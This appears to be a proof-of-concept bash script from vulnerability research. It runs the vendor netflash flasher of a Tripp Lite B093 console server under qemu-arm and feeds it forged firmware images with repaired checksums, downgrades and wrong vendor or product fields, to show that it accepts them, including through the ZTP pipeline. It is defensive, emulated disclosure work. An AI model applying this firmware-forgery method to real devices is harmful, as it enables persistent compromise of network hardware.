#!/bin/bash
# Emulation PoC for Tripp Lite B093 4.12.3 (B09-12): the vendor flasher accepts forged firmware.
#
# Everything runs on the server: the unmodified vendor /bin/netflash (ARMv7 hard-float, uClibc)
# is executed under qemu-arm in a jail (nf_jail.sh) and fed with images forged from the official
# release by ../forge_image.py.  No device and no network target is involved.
# Output: OUTDIR/netflash_poc.log (also stdout).
#
# usage: run_netflash_poc.sh ROOTFS ORIGINAL.flash OUTDIR
#   ROOTFS   extracted firmware root filesystem (contains bin/netflash, lib/)
#   OUTDIR   scratch (images, fake flash, logs); must not be the rootfs
set -u
ROOTFS=$(readlink -f "$1"); ORIG=$(readlink -f "$2"); OUT=$(readlink -f "$3")
HERE=$(cd "$(dirname "$0")" && pwd)
LOG=$OUT/netflash_poc.log
mkdir -p "$OUT/img"
log() { printf '%s\n' "$*" | tee -a "$LOG"; }

{
log "# Tripp Lite B093 4.12.3 (B09-12) - vendor netflash under qemu-arm, $(date -u +%FT%TZ)"
log "# original image: $(basename "$ORIG") sha256=$(sha256sum "$ORIG" | cut -d' ' -f1)"
log "# vendor /bin/netflash sha256=$(sha256sum "$ROOTFS/bin/netflash" | cut -d' ' -f1)"
log
log "## build the jail pieces (scratch copy of netflash + MTD fake)"
} >/dev/null
python3 -I "$HERE/patch_netflash_jail.py" "$ROOTFS/bin/netflash" "$OUT/netflash" | tee -a "$LOG"
chmod 755 "$OUT/netflash"
clang -target armv7-linux-gnueabihf -nostdlib -shared -fPIC -fuse-ld=lld -O1 \
      -Wl,--hash-style=sysv -Wl,--no-as-needed -o "$OUT/mf.so" "$HERE/mtdfake.c" "$ROOTFS/lib/libdl.so.0" 2>/dev/null
printf 'mtdfake.so built: %s\n' "$(readelf -h "$OUT/mf.so" | command grep Machine | sed 's/ *//')" | tee -a "$LOG"

log ""
log "## forge images (python3 forge_image.py ORIGINAL OUT --set OFF=HEX --version V [--no-fix])"
PATCH_DTB="--set 0x1276ebc=$(printf 'ATTACKER-IMG-1' | xxd -p)"     # DTB model string "TrippLite B093"
forge() { python3 -I "$HERE/../forge_image.py" "$@" 2>&1 | tee -a "$LOG" | command grep -E "^(patch|checksum|wrote)"; }
forge "$ORIG" "$OUT/img/official.flash"
forge "$ORIG" "$OUT/img/evil_9.99.9.flash" ${PATCH_DTB} --set 0x1c=deadbeef --version 9.99.9
forge "$ORIG" "$OUT/img/badsum_9.99.9.flash" ${PATCH_DTB} --set 0x1c=deadbeef --version 9.99.9 --no-fix
forge "$ORIG" "$OUT/img/older_4.12.2.flash" ${PATCH_DTB} --version 4.12.2
forge "$ORIG" "$OUT/img/wrong_vendor.flash" ${PATCH_DTB} --version 9.99.9 --vendor Attackers
forge "$ORIG" "$OUT/img/wrong_product.flash" ${PATCH_DTB} --version 9.99.9 --product X000
log "evil_9.99.9.flash differs from the official image in $(cmp -l "$ORIG" "$OUT/img/evil_9.99.9.flash" | wc -l) bytes; sha256 list:"
(cd "$OUT/img" && sha256sum *.flash) | tee -a "$LOG"

# fake 32 MiB NOR flash holding the official 4.12.3 image, rest erased (0xff)
python3 -I - "$ORIG" "$OUT/fakeflash.bin" <<'PY' 2>&1 | tee -a "$LOG"
import sys
img = open(sys.argv[1], 'rb').read()
open(sys.argv[2], 'wb').write(img + b'\xff' * (32 * 1024 * 1024 - len(img)))
print("fakeflash.bin: official image at offset 0, 0xff up to 32 MiB")
PY


JAIL() { # JAIL "title" [env...] [--stdin F] -- netflash args...
    local title=$1; shift
    log ""; log "=== $title"
    local n=0; local t0=$(date +%s)
    timeout 150 bash "$HERE/nf_jail.sh" "$ROOTFS" "$OUT" "$@" 2>&1 | tr -d '\r' \
        | cut -c1-200 | command grep -v -E 'MEMGETINFO|/dev/flash/rootfs|^$|Couldn.t open path|^[0-9.]+K[ .]*[0-9]*%' \
        | grep -v -E '^\s+[0-9]+K[0-9 ]*%$|^([0-9]+K[ .]+)+[0-9]*%?$' | tee -a "$LOG"; n=${PIPESTATUS[0]}
    log "--- exit=$n  ($(( $(date +%s) - t0 )) s)"
}

log ""; log "## cases: file mode, throw-away check (-t) and no process kill (-k)"
JAIL "netflash -v" -- -v
JAIL "netflash -t -k img/official.flash      (vendor release = content of the fake flash)" -- -t -k img/official.flash
JAIL "netflash -t -k img/evil_9.99.9.flash   (FORGED: 24 bytes changed, 16-bit sum recomputed)" -- -t -k img/evil_9.99.9.flash
JAIL "netflash -t -k img/badsum_9.99.9.flash (same edits, checksum NOT repaired: control)" -- -t -k img/badsum_9.99.9.flash
JAIL "netflash -t -k -n img/badsum_9.99.9.flash    (-n = no checksum check)" -- -t -k -n img/badsum_9.99.9.flash
JAIL "netflash -t -k img/older_4.12.2.flash        (older version = downgrade)" -- -t -k img/older_4.12.2.flash
JAIL "netflash -t -k -i img/older_4.12.2.flash  (-i = ignore version, as the ZTP/USB scripts pass)" -- -t -k -i img/older_4.12.2.flash
JAIL "netflash -t -k img/wrong_vendor.flash" -- -t -k img/wrong_vendor.flash
JAIL "netflash -t -k img/wrong_product.flash" -- -t -k img/wrong_product.flash

log ""; log "## ZTP pipeline, /etc/scripts/backup-url line 284: secure_download \"\$url\" | netflash -\$nf -- -"
JAIL "cat img/evil_9.99.9.flash | netflash -t -ZkiE -- -   (FORGED image; -t added so nothing is written)" --stdin "$OUT/img/evil_9.99.9.flash" -- -t -ZkiE -- -
JAIL "cat img/older_4.12.2.flash | netflash -t -ZkiE -- -  (older image, differs from flash only near its tail)" --stdin "$OUT/img/older_4.12.2.flash" -- -t -ZkiE -- -
JAIL "cat img/official.flash | netflash -t -ZkiE -- -      (vendor release: control)" --stdin "$OUT/img/official.flash" -- -t -ZkiE -- -
JAIL "cat img/evil_9.99.9.flash | netflash -ZkiE -- -     (exact vendor command line, no -t)" --stdin "$OUT/img/evil_9.99.9.flash" -- -ZkiE -- -
log "    (the MTD fake refuses MEMERASE: the fake flash file is left unchanged, netflash exit 34)"


log ""; log "## end $(date -u +%FT%TZ)"
